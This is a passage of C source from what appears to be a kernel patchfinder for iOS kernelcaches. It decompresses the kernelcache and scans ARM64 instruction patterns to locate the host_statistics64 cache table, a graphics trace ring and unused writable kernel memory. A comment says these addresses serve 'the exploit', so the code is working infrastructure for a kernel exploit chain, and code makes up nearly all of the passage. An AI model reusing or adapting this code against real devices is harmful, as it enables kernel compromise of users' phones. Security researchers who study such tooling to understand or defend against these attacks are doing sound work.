    *target = r->filesetBase + (raw & 0x3fffffffull);
    return 0;
}

static int kpf_host_stats(KPFContext *c, KPFResult *r) {
    KPFCode code;
    if (kpf_code(c, &c->kernel, &code)) {
        return kpf_fail(c, "kernel has no __TEXT_EXEC");
    }
    unsigned hits = 0;
    uint64_t signature = 0, table = 0, lock = 0;
    const char *variant = "";
    for (size_t off = 20; off + 24 <= code.size; off += 4) {
        uint32_t w0 = rd32(code.code + off);
        uint64_t pc = code.vmaddr + off, cache = 0, lockAddress = 0;
        // mov w8, #0x28 ; umull x9, w23, w8 ; adrp/add cache
        if (w0 == 0x52800508u && rd32(code.code + off + 4) == 0x9ba87ee9u) {
            if (adrp_add(pc + 8, rd32(code.code + off + 8),
                         rd32(code.code + off + 12), &cache) ||
                adrp_add(pc - 20, rd32(code.code + off - 20),
                         rd32(code.code + off - 16), &lockAddress)) continue;
            variant = "umull";
        // mov w8, w23 ; adrp/add cache ; mov w10, #0x28 ; maddpt
        } else if (w0 == 0x2a1703e8u &&
                   rd32(code.code + off + 12) == 0x5280050au &&
                   rd32(code.code + off + 16) == 0x9b6a2508u) {
            if (adrp_add(pc + 4, rd32(code.code + off + 4),
                         rd32(code.code + off + 8), &cache) ||
                adrp_add(pc - 20, rd32(code.code + off - 20),
                         rd32(code.code + off - 16), &lockAddress)) continue;
            variant = "maddpt";
        } else {
            continue;
        }
        ++hits;
        signature = pc;
        table = cache;
        lock = lockAddress;
        snprintf(r->hostStatsVariant, sizeof r->hostStatsVariant, "%s",
                 variant);
    }
    if (hits != 1) {
        return kpf_fail(c, "host_statistics64 signature count is %u", hits);
    }
    r->hostStatsSignature = signature;
    r->hostStatsTable = table;
    r->hostVMInfo64ControlBase = table + KPF_HOST_ENTRY_STRIDE;
    r->hostVMInfo64DataBase = lock + 8;

    // Each 0x28-byte entry ends with {data pointer, count}. Entry 1 is
    // HOST_VM_INFO64 and must agree with the address taken from the code.
    uint64_t data[10] = {0};
    uint64_t count[10] = {0};
    for (unsigned i = 1; i < 10; ++i) {
        uint64_t entry = table + i * KPF_HOST_ENTRY_STRIDE;
        size_t off;
        if (kpf_v2o(c, entry + 0x20, 8, &off)) break;
        count[i] = rd64(c->data + off);
        if (kpf_fixup(c, r, entry + 0x18, &data[i])) data[i] = 0;
    }
    if (data[1] != r->hostVMInfo64DataBase || count[1] != 0x68) {
        return kpf_fail(c, "HOST_VM_INFO64 cache entry disagrees with code "
                        "(0x%llx/%llu)", (unsigned long long)data[1],
                        (unsigned long long)count[1]);
    }
    // host_statistics64 flavor 3 (count 4) uses entry 7 and flavor 5
    // (count 12) uses entry 2.
    if (data[7] && count[7] == 4 && data[2] && count[2] == 12) {
        r->bulkReadControlBase = table + 7 * KPF_HOST_ENTRY_STRIDE;
        r->bulkReadDataBase = data[7];
        r->bulkReadFlavor = 3;
        r->bulkReadCount = 4;
        r->bulkReadAckControlBase = table + 2 * KPF_HOST_ENTRY_STRIDE;
        r->bulkReadAckDataBase = data[2];
        r->bulkReadAckFlavor = 5;
        r->bulkReadAckCount = 12;
    }
    return 0;
}

// ---------------------------------------------------------------------------
// trace ring and scratch

static int kpf_trace_ring(KPFContext *c, KPFResult *r) {
    const KPFSegment *data = kpf_segment(&c->graphics, "__DATA");
    if (!data || data->vmsize < KPF_TRACE_RING_OFFSET + KPF_TRACE_RING_SIZE +
        8) {
        return kpf_fail(c, "IOMobileGraphicsFamily __DATA too small for ring");
    }
    r->traceRingBase = data->vmaddr + KPF_TRACE_RING_OFFSET;
    r->traceRingCounter = r->traceRingBase + KPF_TRACE_RING_SIZE;

    // Confirm with the code: one routine takes the address of both.
    KPFCode code;
    if (!kpf_code(c, &c->graphics, &code)) {
        uint64_t fns[4];
        if (functions_referencing(&code, r->traceRingCounter, fns, 4) >= 1 &&
            functions_referencing(&code, r->traceRingBase, fns, 4) >= 1) {
            r->traceRingCodeVerified = 1;
        }
    }
    return 0;
}

static int kpf_zero_filled(const KPFContext *c, uint64_t address,
                           uint64_t length) {
    size_t off;
    if (kpf_v2o(c, address, (size_t)length, &off)) {
        // Beyond the file-backed part of a segment is zero-fill by
        // definition; only accept it when it is still inside the segment.
        for (unsigned i = 0; i < c->top.segmentCount; ++i) {
            const KPFSegment *s = &c->top.segments[i];
            if (address >= s->vmaddr + s->filesize &&
                address + length <= s->vmaddr + s->vmsize) return 1;
        }
        return 0;
    }
    for (uint64_t i = 0; i < length; ++i) {
        if (c->data[off + i]) return 0;
    }
    return 1;
}

static int kpf_scratch(KPFContext *c, KPFResult *r) {
    r->scratchSize = KPF_SCRATCH_SIZE;

    // 1. Anonymous writable padding right before __LINKINFO that no fileset
    //    image owns.
    if (c->linkinfo && c->highestImageDataEnd &&
        c->linkinfo - c->highestImageDataEnd >= KPF_SCRATCH_SIZE) {
        uint64_t base = c->linkinfo - KPF_SCRATCH_SIZE;
        if (kpf_zero_filled(c, base, KPF_SCRATCH_SIZE)) {
            r->scratchBase = base;
            r->scratchKind = KPFScratchPrelinkTail;
            return 0;
        }
    }

    // 2. Linker padding after the kernel's last __DATA section.
    const KPFSegment *data = kpf_segment(&c->kernel, "__DATA");
    if (data) {
        uint64_t end = data->vmaddr + data->vmsize;
        uint64_t base = end - KPF_SCRATCH_SIZE;
        if (data->lastSectionEnd <= base) {
            r->scratchBase = base;
            r->scratchKind = KPFScratchKernelDataTail;
            return 0;
        }
    }

    // 3. Tail of the graphics trace ring. The exploit resets the ring
    //    counter before each use so live records start far from the tail.
    r->scratchBase = r->traceRingCounter - KPF_SCRATCH_SIZE;
    r->scratchKind = KPFScratchTraceRingTail;
    return 0;
}

const char *kpf_scratch_kind_name(KPFScratchKind kind) {
    switch (kind) {
    case KPFScratchPrelinkTail: return "prelink-tail";
    case KPFScratchKernelDataTail: return "kernel-data-tail";
    case KPFScratchTraceRingTail: return "trace-ring-tail";
    default: return "none";
    }
}

int kpf_derive(const uint8_t *kernelcache, size_t size, KPFResult *result,
               char *error, size_t errorSize) {
    KPFContext context = {0};
    KPFContext *c = &context;
    c->data = kernelcache;
    c->size = size;
    c->error = error;
    c->errorSize = errorSize;
    if (error && errorSize) error[0] = 0;
    memset(result, 0, sizeof *result);
    if (!kernelcache || size < 0x1000) return kpf_fail(c, "kernelcache too small");
    if (kpf_parse(c, result)) return -1;

    const KPFSegment *text = kpf_segment(&c->kernel, "__TEXT");
    const KPFSegment *exec = kpf_segment(&c->kernel, "__TEXT_EXEC");
    const KPFSegment *linkinfo = kpf_segment(&c->kernel, "__LINKINFO");
    if (!text || !exec || !linkinfo || !c->top.segmentCount) {
        return kpf_fail(c, "kernel segments missing");
    }
    c->linkinfo = linkinfo->vmaddr;
    result->staticKernelBase = text->vmaddr;
    result->imageSize = linkinfo->vmaddr - text->vmaddr;
    result->textExecBase = exec->vmaddr;
    result->textExecProbeSize = exec->vmsize < 0x100000 ? exec->vmsize :
        0x100000;
    result->filesetBase = c->top.segments[0].vmaddr;

    if (kpf_host_stats(c, result)) return -1;
    if (kpf_trace_ring(c, result)) return -1;
    if (kpf_scratch(c, result)) return -1;
    if (kpf_ane_geometry(c, result)) return -1;
    kpf_process_layout(c, result);

    // Every derived address must sit inside the measured image.
    uint64_t low = result->staticKernelBase;
    uint64_t high = low + result->imageSize;
    const uint64_t addresses[] = {
        result->hostVMInfo64ControlBase, result->hostVMInfo64DataBase,
        result->traceRingBase, result->traceRingCounter, result->scratchBase,
        result->scratchBase + result->scratchSize - 1,
    };
    for (size_t i = 0; i < sizeof addresses / sizeof addresses[0]; ++i) {
        if (addresses[i] < low || addresses[i] >= high) {
            return kpf_fail(c, "derived address 0x%llx outside the image",
                            (unsigned long long)addresses[i]);
        }
    }
    return 0;
}

int kpf_derive_file(const char *path, KPFResult *result, char *error,
                    size_t errorSize) {
    if (error && errorSize) error[0] = 0;
    int fd = open(path, O_RDONLY);
    struct stat st;
    if (fd < 0 || fstat(fd, &st) || st.st_size < 0x1000) {
        if (fd >= 0) close(fd);
        if (error) snprintf(error, errorSize, "cannot open kernelcache");
        return -1;
    }
    size_t rawSize = (size_t)st.st_size;
    uint8_t *raw = mmap(NULL, rawSize, PROT_READ, MAP_PRIVATE, fd, 0);
    close(fd);
    if (raw == MAP_FAILED) {
        if (error) snprintf(error, errorSize, "cannot map kernelcache");
        return -1;
    }
    int status;
    if (rd32(raw) == KPF_MH_MAGIC_64) {
        status = kpf_derive(raw, rawSize, result, error, errorSize);
    } else {
        // IM4P wrapper around an LZFSE payload.
        size_t offset = 0;
        for (size_t i = 0; i + 4 < rawSize && i < 4096; ++i) {
            if (!memcmp(raw + i, "bvx", 3)) { offset = i; break; }
        }
        size_t capacity = 512u << 20;
        uint8_t *decoded = offset ? mmap(NULL, capacity,
            PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0) : MAP_FAILED;
        size_t length = decoded == MAP_FAILED ? 0 : compression_decode_buffer(
            decoded, capacity, raw + offset, rawSize - offset, NULL,
            COMPRESSION_LZFSE);
        if (!length) {
            if (error) snprintf(error, errorSize, "kernelcache is not a "
                                "Mach-O or LZFSE IM4P");
            status = -1;
        } else {
            status = kpf_derive(decoded, length, result, error, errorSize);
        }
        if (decoded != MAP_FAILED) munmap(decoded, capacity);
    }
    munmap(raw, rawSize);
    return status;
}
